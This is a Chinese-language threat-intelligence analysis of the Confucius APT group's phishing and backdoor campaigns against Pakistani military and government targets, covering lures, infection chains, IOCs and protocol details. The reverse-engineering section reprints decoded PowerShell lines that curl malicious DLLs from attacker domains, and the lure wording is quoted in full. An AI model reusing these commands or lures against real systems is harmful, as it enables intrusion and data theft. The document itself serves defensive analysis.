# [APT] Confucius APT 仿冒军警安全警报Word宏与后门切换行动

* **攻击类型**：国家级 APT 定向鱼叉钓鱼与多载体演化渗透（口令加密 `.docm` 宏诱饵 / `PPSX` 假损坏页面 / 双扩展名 `.pdf.lnk` 快捷方式 + `fixmapi.exe` 白加黑 DLL 侧载 + 从 `WooperStealer` 窃密者演进至 Scoop/Python 跨平台轻量后门 `AnonDoor`）
* **活跃时间与地区**：Confucius（孔子）组织自 2013 年起持续活跃；2021 年 2–8 月开展巴基斯坦军政与税务部门专项攻击（Trend Micro 2021 年 8 月 17 日披露）；2024 年 12 月至 2025 年 9 月实施载体切换与后门升级行动（FortiGuard Labs 2025 年 10 月 2 日披露） · 聚焦南亚地区，核心锁定巴基斯坦政府机构、武装部队（陆海空及三军公共关系处 ISPR）、国防承包商与关键行业（基础设施位于巴基斯坦 ExpressVPN 出口节点或自建邮件服务器） · 定量指标：Trend Micro 披露 5 个关联恶意加密文档 SHA-256、17 个仿冒巴方军政与媒体域名；FortiGuard Labs 披露 2024–2025 行动跨度 10 个月、包含 8 个核心 SHA-256 载荷与 8 个 C2/投递域名，以及 `AnonDoor` 支持的 8 类远程指令与针对 Firefox/Edge 的专项凭证导出脚本
* **涉事软件与样本**：
  * **伪装身份与发件账号**：巴基斯坦三军公共关系处 `info@ispr.gov.pk`、`alert@ispr.gov.pk`、国防住宅管理局（Defense Housing Authority）、巴基斯坦联邦税务局（`latest_info@fbr.news`、`notice@fbr.news`、`alert@fbr.news`）、新闻媒体仿冒发件人 `thenewsinernational@mailerservice.directory`（与 Patchwork 组织共用 `mailerservice[.]directory`）
  * **武器化诱饵与本地实样**：
    * `Pegasus_List.docm`（`171,008` 字节，OLE2 AES-256 口令加密 `.docm`，SHA-256：`dacf7868a71440a7d7d8797caca1aa29b7780801e6f3b3bc33123f16989354b2`，2021-08-17 捕获）
    * `update.bin`（`234,473` 字节标准 RTF 武器化文档，魔数 `7b5c72746631`，SHA-256：`8ecf1c276e10e3f3e9f7bc9e728fde9abea23348a2af6ce70269008d632a412d`，2021-02-07 捕获）
    * 其他公开披露诱饵：`Document.ppsx`（SHA-256：`c91917ff2cc3b843cf9f65e5798cd2e668a93e09802daa50e55a842ba9e505de`）、`mango44NX.doc`（VBScript）、`Invoice_Jan25.pdf.lnk`（`5a0dd2451a1661d12ab1e589124ff8ecd2c2ad55c8f35445ba9cf5e3215f977e`）、`NLC.pdf.lnk`（`4206ab93ac9781c8367d8675292193625573c2aaacf8feeaddd5b0cc9136d2d1`）
  * **恶意家族与载荷**：`WooperStealer`（.NET `Class1.Wooper` 文件窃密木马）、`AnonDoor`（从 MSIL 演化为 Python 字节码 `winresume.pyc`，SHA-256：`06b8f395fc6b4fda8d36482a4301a529c21c60c107cbe936e558aef9f56b84f6`、`11391799ae242609304ef71b0efb571f11ac412488ba69d6efc54557447d022f`）、`skfk.txt`（文档 Comments 属性提取之 .NET DLL）、`Mapistub.dll` / `python313.dll`（侧载加载器）；被滥用白程序 `C:\Windows\System32\fixmapi.exe`（复制重命名为 `Swom.exe` 或 `BlueAle.exe`）
  * **仿冒域名与 C2**：2021 年基础设施 `parinari[.]xyz`、`pirnaram[.]xyz`（后置 Cloudflare）、`pemra[.]email`、`ispr[.]email`、`fbr[.]news`、`defencepk[.]email`、`pakistanarmy[.]email`、`pmogovpk[.]email`、`mailerservice[.]directory`、`cnic-update[.]com`、`cnic-ferify[.]live`、`fbr-update[.]com`、`download.fbr[.]tax`、`api.priveetalk[.]com`；2024–2025 年基础设施 `greenxeonsr[.]info`、`cornfieldblue[.]info`、`hauntedfishtree[.]info`、`marshmellowflowerscar[.]info`、`petricgreen[.]info`、`bloomwpp[.]info`、`dropmicis[.]info`、`martkartout[.]info`
  * **高危权限与规避手法**：AES-256 Office 口令加密绕过邮件网关扫描、Office 宏（`Enable Content`）社会工程、OLE 远程脚本（`slide1.xml.rels`）、DLL 搜索顺序劫持 / 侧载（`fixmapi.exe`）、注册表 `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\load` 持久化、计划任务 `NetPolicyUpdate`、Scoop 便携 Python 环境自部署、`FileAttributes.Hidden` 隐藏载荷、未来编译时间戳伪造（2060 / 2099 年）及 C2 地理围栏限制

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：两步式“养号建立信任 + 紧急警报/权威公文”鱼叉投递

* **行为序列与强迫交互**：
  1. **案例一（2021 年 8 月，Pegasus 间谍软件安全警报两步式钓鱼）**：
     * **第一步（无害铺垫）**：攻击者首先伪造巴基斯坦三军公共关系处（ISPR）邮箱 `info@ispr.gov.pk` 发送一封**不含任何恶意载荷**的普通邮件，内容直接抄录自巴基斯坦正规报纸报道，以此通过目标初步信任检验并在邮件往来中建立交互预期。
     * **第二步（危机收网）**：两天后，攻击者改用伪造邮箱 `alert@ispr.gov.pk`（经巴基斯坦 ExpressVPN 出口节点或自控服务器发出，正文中插入巴基斯坦陆军、空军、海军及公共关系部官方徽标）发送“Pegasus 间谍软件紧急安全警报”，内含 `cutt.ly` 短链（注意：哪怕收件人点击邮件底部的 `"unsubscribe"` 退订链接，同样会跳转下载来自 `parinari[.]xyz` 的恶意文档）以及用于打开加密 Word 文档的解密口令；同月另有一支线直接附件投递口令加密的 `Pegasus_List.docm`（AES-256 `EncryptedPackage`），口令随正文或分信发送，使不具备解密能力的邮件网关和静态杀软完全失明。
     * 同月还观测到另一支线冒充巴基斯坦**国防住宅管理局（Defense Housing Authority）**投递相同窃密载荷；2021 年 4 月行动则冒充巴基斯坦**联邦税务局（FBR）**分两封邮件分别投递加密文档与解锁口令。
  2. **案例二（2024 年 12 月至 2025 年 8 月，极简权威公文与双扩展名快捷方式投递）**：2024 年 12 月面向巴基斯坦目标投递 `Document.ppsx` 幻灯片，采用权威冒充、极简上下文与催促行动语境；2025 年 3 月与 8 月分别改为直接投递伪装成 PDF 发票与公文的恶意快捷方式 `Invoice_Jan25.pdf.lnk` 及 `NLC.pdf.lnk`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（2021 年 8 月 ISPR 冒充警报邮件，Trend Micro 披露）】**
> * 邮件伪装为巴基斯坦军方针对 NSO Group Pegasus 间谍软件的安全警报，提供 `cutt.ly` 短链与恶意加密 Word 文档的解密口令（另有 `"unsubscribe"` 退订链接同样指向恶意下载域名 `parinari[.]xyz`）。
>
> **【原文转述话术（2024 年 12 月 `Document.ppsx` 钓鱼邮件，FortiGuard Labs 披露）】**
> * 邮件借助权威身份冒充、极简上下文信息以及明确指向附件操作的行动催促请求（action-oriented request），诱使收件人打开附件启动感染链。

#### 阶段 2：端内假自查表单 / 假“页面损坏”错误强迫启用宏或跳转掩护文档

* **行为序列与强迫交互**：
  1. **案例一（`Pegasus_List.docm` 端内强迫交互）**：受害者手动输入邮件附带的密码解锁打开 `Pegasus_List.docm` 后，Word 顶部出现黄色安全警告栏提示已禁用活动内容；文档正文以大字红标 `"THE PEGASUS PROJECT “A Global Investigation”"` 与 ISPR 总部照片及四军徽标背书，声称“以色列私营间谍软件正在入侵巴基斯坦国防人员手机”，并提供带 `+92-` 区号前缀的 `"Mobile No:"` 输入框和绿色 `"SUBMIT"` 按钮供收件人自查号码是否泄露。当受害者无法正常提交时，页面底部醒目红字直接指令其点击顶部 **`Enable Content`** 启用宏后重试；若启用宏后输入任意号码点击 `SUBMIT`，输入框会返回 `"Phone Number Not Found."` 安抚受害者。
  2. **案例二（`Document.ppsx` 与 `.pdf.lnk` 分散注意力掩护）**：打开 `Document.ppsx` 后，幻灯片故意显示 `"Corrupted Page"`（页面损坏）错误提示以掩盖后台 `slide1.xml.rels` OLE 远程脚本触发；而在 2025 年 3 月与 8 月的 `.pdf.lnk` 行动中，恶意快捷方式在后台静默下载 `file.pdf` 至 `%TMP%` 目录并**立即在前台打开该正常 PDF 诱饵文档**，借正常阅读界面转移目标注意力。

![阶段 2 实景（报告原图）：Confucius 投递的 Pegasus 间谍软件主题恶意 Word 文档界面，以 ISPR 大楼与军徽背书、设置手机号自查框并在底部红字诱导点击“Enable Content / Enable Macro”](../assets/report_screenshots/p5_apt/www-trendmicro-com-5e641e7da2_60859c95.png)

* **真实诱骗原话 / 界面文案**：

> **【`Pegasus_List.docm` 恶意文档界面全文与强迫启用宏话术（Trend Micro 报告 Figure 2 实景）】**
> * 顶部安全栏：`SECURITY WARNING Some active content has been disabled. Click for more details. [Enable Content]`（安全警告：部分活动内容已被禁用。点击查看详情。[启用内容]）
> * 文档主标题：`"THE PEGASUS PROJECT “A Global Investigation”"`（“飞马”计划——一项全球调查）
> * 副标题：`"Private Israeli Spyware hacking cellphones of Pak Defence Personnel"`（以色列私营间谍软件正在入侵巴基斯坦国防人员手机）
> * 交互提示与按钮：`"Enter details to check: -"` / `"Mobile No: +92-"` / `"[SUBMIT]"`
> * 底部红色强迫指令：`"Note: If unable to submit, then enable content / enable macro and try again."`（注意：若无法提交，请启用内容 / 启用宏后再试。）
> * 提交后欺骗回显：`"Phone Number Not Found."`（未发现该手机号码。）
>
> **【2024 年 12 月 `Document.ppsx` 伪装错误弹窗文案】**
> * `"Corrupted Page"`（页面已损坏）

#### 阶段 3：`Comments` 属性隐写 / `fixmapi.exe` 白加黑 DLL 侧载与环境自部署

* **行为序列与强迫交互**：
  1. **2021 年宏加载链（4 阶段无明文落地）**：启用宏后，VBA 从文档 `"Comments"` 属性读取隐藏内容在 `%TEMP%` 生成 `.NET` DLL `skfk.txt`，再由 PowerShell 加载进内存；经 Stage 1–3 从 `parinari[.]xyz` 拉取 ASCII 编码载荷并在内存中转为二进制动态跳转，配合计划任务持久化，最终 Stage 4 窃密主体全程不以明文落盘（DLL 编译时间戳均篡改为 `2060`、`2099` 等未来年份）。
  2. **2024–2025 年 `fixmapi.exe` 白加黑侧载链**：
     * `Document.ppsx` 触发的 VBScript（`mango44NX.doc`）或 `.lnk` 解码的 PowerShell（`NLC.pdf.lnk` 使用数值数组减 217 还原脚本）调用 `MSXML2.XMLHTTP` 或 `curl` 下载恶意 DLL（`Mapistub.dll` 或 `python313.dll`），同时将系统合法程序 `C:\Windows\System32\fixmapi.exe` 复制为 `%AppData%\Swom.exe` 或 `%LocalAppData%\BlueAle.exe`。
     * 早期版本将路径写入注册表 `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\load` 并借 `Shell.Application` 启动侧载；2025 年 8 月新版则通过 `python313.dll` 先下载 `hjopjhfgda.ps1` 自动安装 **Scoop 包管理器与便携版 Python 环境**，再通过 `GetByteArrayAsync` 下载编译后的 Python 字节码后门 `%LOCALAPPDATA%\winresume.pyc`（置 `FileAttributes.Hidden` 隐藏属性），最后注册名为 `NetPolicyUpdate` 的无控制台窗口计划任务，每 5 分钟调用 `%USERPROFILE%\scoop\apps\python\current\pythonw.exe` 运行之。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增用户交互文案（`fixmapi.exe`、`winresume.pyc` 及 `NetPolicyUpdate` 计划任务均在后台静默执行）。

#### 阶段 4：窃密器（`WooperStealer`）向全功能 Python 后门（`AnonDoor`）切换收割

* **行为序列与强迫交互**：
  1. **第一代收割载荷（`WooperStealer`，2021–2025 年 3 月）**：遍历本机所有逻辑驱动器（`Directory.GetLogicalDrives`）以及每位用户的 `Documents`、`Downloads`、`Desktop`、`Pictures` 目录，按白名单扩展名（`.txt`、`.pdf`、`.png`、`.jpg`、`.doc/.docx`、`.xls/.xlsx/.xlsm/.xlm`、`.ppt/.pptx`、`.odp/.ods/.odt`、`.rtf`、`.eml`、`.pst`、`.zip/.rar`）扫描文档与邮件归档。通过对比 C2 下发的按机器名+用户名定制的 MD5 排除列表或本地文件哈希（POST 参数 `value1=<SerialNumber>_<ComputerName>_<UserName>`、`value2=<路径>`、`value3=<Hash>`）避免重复回传，将敏感文件外传至 `pirnaram[.]xyz` 或 `marshmellowflowerscar[.]info`（2021 年 4 月行动经 FTP 外传）。
  2. **第二代收割载荷（Python 版 `AnonDoor`，2025 年 8–9 月）**：
     * 写入 `%TEMP%\wctDD1A.tmp` 控制重型任务至少间隔 6 分钟执行，降低动静。
     * 依次请求 `api.ipify.org`、`ipinfo.io/ip`、`icanhazip.com`、`ifconfig.me/ip` 获取公网 IP 并借助 `ip-api.com`、`ipwhois.app` 判定地理位置，执行 `wmic csproduct get uuid` 及 `GetDiskFreeSpaceExW` 枚举 `A:\–Z:\` 磁盘容量，使用 `$!!$` 拼接写入参数 `uhhg` 与 `fhgfh` 回连 C2（C2 实施地理访问控制，仅响应巴基斯坦等特定地区受害者）。
     * 通过 `cuud` 参数拉取任务指令（以 `#$$` 分隔），执行包括远程命令 `CmdExecution`、屏幕截图 `Screenshoot`（从 `bloomwpp[.]info` 拉取 `dsdcrjhdeenidufoft.py` 回传 PNG Base64）、目录与文件枚举、文件/文件夹回传以及 2025 年 9 月新增的 `PasswordDumper`（内存中缓存并按需运行 Firefox 凭证导出脚本 `Fohjdfj783mq9XX.py` 与 Edge 凭证导出脚本 `Fodkh3897mgfdjiuED.py`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（全部侦察、截屏、凭据导出与数据外传均为后台静默操作）。

---

### 真实样本静态逆向与代码对抗特征

* **加密宏文档与双 OLE RTF 实样静态取证（本地样本实测）**：
  * **`Pegasus_List.docm`（`dacf7868a714...`，`171,008` 字节）**：OLE2 `EncryptedPackage` 容器（魔数 `0xd0cf11e0`），明文 XML 加密头实测包含 `xmlns="hxxp://schemas[.]microsoft[.]com/office/2006/encryption"`、`keyBits="256"` 与 `keyEncryptor/password` 元素，证实采用 AES-256 口令加密包裹宏代码与正文，致使邮件网关与静态查杀在无口令状态下无法解析内部宏逻辑。
  * **`update.bin`（`8ecf1c276e10...`，`234,473` 字节）**：标准 RTF 容器（魔数 `7b5c72746631`，`{\rtf1 ...}`），前置 Word 标准字体与主题表，尾部接大段 `00/ff` 填充与嵌入二进制数据块，并内嵌双 `\objemb` + `\objclass Package` + `\objdata` 原生 OLE 打包对象结构。
* **2025 年 3 月与 8 月 `.lnk` PowerShell 解码下载命令（FortiGuard Labs 逆向）**：
  * 2025-03 `Invoice_Jan25.pdf.lnk` 解码 `$x` 变量：
    ```powershell
    curl -o ($pa + '\mapistub.dll') "hxxps://petricgreen[.]info/RPXFD38WAPR7.rko";
    $j=$env:TMP + '\file.pdf'; curl -o $j "hxxps://petricgreen[.]info/BWN9ZAP.rko";
    ```
  * 2025-08 `NLC.pdf.lnk` 通过 `%{[char]($_-217)}` 偏移解码后执行 `IEX`：
    ```powershell
    curl -o ($pa + '\python313.dll') "bloomwpp.info/KM9XFY.kut";
    curl -o $c "bloomwpp.info/WTBXX46.kut";
    $j=$env:TMP + '\file.pdf'; curl -o $j "bloomwpp.info/JRC89.kut";
    ```
* **持久化与载荷加载路径特征（FortiGuard Labs 逆向）**：
  * 2024-12 注册表持久化键：`HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\load` → 指向 `%AppData%\Swom.exe`（由 `fixmapi.exe` 复制并侧载 `%LocalAppData%\Mapistub.dll`）。
  * 2025-08 计划任务持久化：任务名 `NetPolicyUpdate`，每 5 分钟运行 `%USERPROFILE%\scoop\apps\python\current\pythonw.exe %LOCALAPPDATA%\winresume.pyc`（经 `%TEMP%\_CL_cb7565c393993c050319426106747613in.ps1` / `hjopjhfgda.ps1` 自动配置 Scoop）。
* **`AnonDoor` Python 字节码协议字段（FortiGuard Labs 反编译 `winresume.pyc`）**：
  * 上行字段：`uhhg`（系统指纹，字段分隔符 `$!!$`）、`fhgfh`（磁盘信息，格式如 `C:476GB/ Free-120GB`）、`cuud`（请求任务）、`sout=<ID>@$$@<raw_task_data>`、`SCtat`（回传 Base64 编码之 `<uuid>!$$$!Screenshoot!$$$!<command>###<module_url>!$$$!<ID>!$$$!<PNG_base64>`）。
  * 支持任务指令：`CmdExecution`、`Screenshoot`、`fileListing`、`DownloadFile`、`Directory_listing`、`FolderDownload`、`basicinfo`、`PasswordDumper`（硬编码拉取 `Fohjdfj783mq9XX.py` 与 `Fodkh3897mgfdjiuED.py`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [FortiGuard Labs: Confucius Espionage From Stealer to Backdoor](https://www.fortinet.com/blog/threat-research/confucius-espionage-from-stealer-to-backdoor)
  * [Trend Micro: Confucius Uses Spyware-Related Lures](https://www.trendmicro.com/en/research/21/h/confucius-uses-pegasus-spyware-related-lures-to-target-pakistani.html)
* **真实下载样本**：
  * **Confucius AES-256 加密诱饵 `Pegasus_List.docm`**：SHA-256：`dacf7868a71440a7d7d8797caca1aa29b7780801e6f3b3bc33123f16989354b2`（MalwareBazaar 来源池标签：`apt, Confucius, maldoc`） | 本地归档路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Confucius-EncryptedDocm_dacf7868a714_dacf7868a71440a7d7d8797caca1aa29b7780801e6f3b3bc33123f16989354b2.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Confucius-EncryptedDocm_dacf7868a71440a7.docm`
  * **Confucius 双 OLE Package 武器化 RTF `update.bin`**：SHA-256：`8ecf1c276e10e3f3e9f7bc9e728fde9abea23348a2af6ce70269008d632a412d`（MalwareBazaar 来源池标签：`AveMariaRAT`） | 本地归档路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Confucius-DualPackage-RTF_8ecf1c276e10_8ecf1c276e10e3f3e9f7bc9e728fde9abea23348a2af6ce70269008d632a412d.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Confucius-DualPackage-RTF_8ecf1c276e10e3f3.rtf`
